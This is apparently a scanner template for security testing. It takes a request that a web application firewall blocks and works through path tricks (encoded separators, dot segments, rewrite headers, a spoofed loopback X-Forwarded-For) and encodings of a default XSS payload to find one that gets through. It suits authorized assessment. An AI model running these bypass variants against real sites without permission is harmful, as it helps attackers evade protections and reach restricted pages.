'use strict';

/**
 * When the edge blocks, what still gets through?
 *
 * The existing 403-bypass template only runs when the baseline is 401/403. That
 * misses both WAFs this project tests: Imperva answers a block with 200 and an
 * error page, F5 with 432. Neither is a 401, so the ladder never ran against
 * the one control the operator actually cares about.
 *
 * This template keys on the block itself - `res.blocked`, a block-page marker,
 * or a block status code - and then walks two ladders against it:
 *
 *   path  : duplicate slash, encoded separator, appended semicolon/extension,
 *           trailing space, case change, dot-segment, and the X-Original-URL /
 *           X-Rewrite-URL header pair
 *   payload: double URL encoding, case mixing, comment splitting, entity
 *           encoding, whitespace padding, null-byte prefix
 *
 * A variant only counts as a bypass when it is NOT blocked, answers below 400,
 * and returns a body larger than a stub. "The edge stopped complaining but the
 * app returned 406" is not a bypass, and recording it as one is how a report
 * loses credibility on the first re-test.
 */

const BLOCK_STATUS = new Set([403, 406, 419, 429, 432, 501, 999]);
const BLOCK_MARKERS = /request rejected|access denied|web page blocked|incident id|support id|reference #|attention required|security policy|unusual traffic/i;

function isBlocked(res) {
  if (!res || !res.ok) return false;
  if (res.blocked) return true;
  if (BLOCK_STATUS.has(res.status) && res.status !== 406) return true;
  return BLOCK_MARKERS.test(String(res.body || ''));
}

function reachedApp(res, minLength) {
  return Boolean(res && res.ok && !isBlocked(res) && res.status < 400 && String(res.body || '').length >= minLength);
}

module.exports = {
  id: 'waf-bypass-ladder',
  name: 'WAF block bypass ladder',
  category: 'Edge / WAF',
  severity: 'High',
  description: 'Starts from a request the edge demonstrably blocks (any status, including a 200 soft-block page) and tries the path, header and encoding variants that make a proxy and an application disagree about what was requested. A variant counts only when it reaches the application with a real body.',
  tags: ['waf', 'bypass', 'edge', 'encoding', 'proxy'],
  params: [
    { name: 'protectedPath', label: 'Blocked path', default: '/admin', placeholder: '/admin or /search' },
    { name: 'param', label: 'Payload parameter', default: 'q' },
    { name: 'payload', label: 'Payload to encode', default: '<script>alert(1)</script>' },
    { name: 'minBody', label: 'Minimum body length', type: 'number', default: 200, help: 'A bypass must return more than a stub' },
  ],
  async run(ctx) {
    const path = String(ctx.params.protectedPath || '/admin');
    const param = String(ctx.params.param || 'q');
    const payload = String(ctx.params.payload || '<script>alert(1)</script>');
    const minBody = Math.max(20, Math.min(20_000, Number(ctx.params.minBody) || 200));

    /* Baseline: is the path itself refused? */
    const baseline = await ctx.http(path);
    const pathBlocked = isBlocked(baseline);
    ctx.log(`baseline ${path} → ${baseline.status} · blocked=${pathBlocked}`);

    /* And is the payload refused on a path that is not? One of the two must be
       blocked or there is nothing to bypass here. */
    const probeUrl = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(payload)}`;
    const probe = await ctx.http(probeUrl);
    const payloadBlocked = isBlocked(probe);
    ctx.log(`payload probe → ${probe.status} · blocked=${payloadBlocked}`);

    if (!pathBlocked && !payloadBlocked) {
      ctx.log('neither the path nor the payload is blocked here; the ladder has nothing to climb');
      return;
    }

    const origin = ctx.base.origin;
    const clean = path.split('?')[0];
    const withoutLead = clean.replace(/^\//, '');

    /* ---- path ladder ---- */
    const pathVariants = pathBlocked ? [
      { label: 'duplicate slash', url: `/${clean}` },
      { label: 'encoded separator', url: `/%2f${withoutLead}` },
      { label: 'appended semicolon', url: `${clean};/` },
      { label: 'appended extension', url: `${clean};.js` },
      { label: 'trailing space', url: `${clean}%20` },
      { label: 'trailing tab', url: `${clean}%09` },
      { label: 'case change', url: clean.replace(/[a-z]/i, (c) => (c === c.toLowerCase() ? c.toUpperCase() : c.toLowerCase())) },
      { label: 'encoded dot segment', url: `${clean}/%2e/` },
      { label: 'dot segment', url: `${clean}/./` },
      { label: 'X-Original-URL', url: '/', headers: { 'X-Original-URL': clean } },
      { label: 'X-Rewrite-URL', url: '/', headers: { 'X-Rewrite-URL': clean } },
      { label: 'X-Forwarded-For loopback', url: clean, headers: { 'X-Forwarded-For': '127.0.0.1' } },
    ] : [];

    for (const variant of pathVariants) {
      const url = variant.url.startsWith('/') ? `${origin}${variant.url}` : variant.url;
      const res = await ctx.http(url, { headers: variant.headers || {} });
      ctx.log(`path · ${variant.label} → ${res.ok ? res.status : res.error} · ${String(res.body || '').length} B`);
      if (!reachedApp(res, minBody)) continue;
      ctx.finding({
        severity: 'High',
        title: `WAF path-rule bypass: ${variant.label} reaches ${clean}`,
        endpoint: res.url,
        confidence: 'confirmed',
        evidence: {
          variant: variant.label,
          requestUrl: res.url,
          headers: variant.headers || {},
          status: res.status,
          length: String(res.body || '').length,
          baselineStatus: baseline.status,
          blockSample: String(baseline.body || '').slice(0, 200),
          sample: String(res.body || '').slice(0, 400),
        },
        note: `Baseline ${baseline.status} (blocked) → variant ${res.status}. Re-test by hand before it goes in a report.`,
      });
      return;
    }

    /* ---- payload ladder ---- */
    if (payloadBlocked) {
      const encodings = [
        { label: 'double url encoding', value: encodeURIComponent(encodeURIComponent(payload)) },
        { label: 'single url encoding', value: encodeURIComponent(payload) },
        { label: 'case mixing', value: payload.replace(/[a-z]/gi, (c) => (Math.random() < 0.5 ? c.toUpperCase() : c.toLowerCase())) },
        { label: 'comment split', value: payload.replace(/(<)(\w+)/, '$1/**/$2') },
        { label: 'entity encoding', value: payload.replace(/</g, '&lt;').replace(/>/g, '&gt;') },
        { label: 'null-byte prefix', value: `%00${encodeURIComponent(payload)}` },
        { label: 'whitespace padding', value: `%20${encodeURIComponent(payload)}%20` },
        { label: 'utf-16-ish padding', value: `%ef%bb%bf${encodeURIComponent(payload)}` },
      ];
      for (const encoding of encodings) {
        const url = `${origin}${clean}${clean.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encoding.value}`;
        const res = await ctx.http(url);
        const body = String(res.body || '');
        ctx.log(`payload · ${encoding.label} → ${res.ok ? res.status : res.error} · ${body.length} B`);
        if (!reachedApp(res, minBody)) continue;
        ctx.finding({
          severity: 'High',
          title: `WAF payload-rule bypass: ${encoding.label} survives`,
          endpoint: res.url,
          param,
          payload: encoding.value,
          confidence: 'likely',
          evidence: {
            encoding: encoding.label,
            status: res.status,
            length: body.length,
            baselineStatus: probe.status,
            blockMarker: (BLOCK_MARKERS.exec(String(probe.body || '')) || [])[0] || '',
            sample: body.slice(0, 400),
          },
          note: 'The edge rejected the plain payload and answered this variant. Confirm the payload actually executes or is interpreted, not merely echoed.',
        });
        return;
      }
    }

    ctx.log('every variant was blocked or answered by the application\'s own error page; no bypass');
  },
};
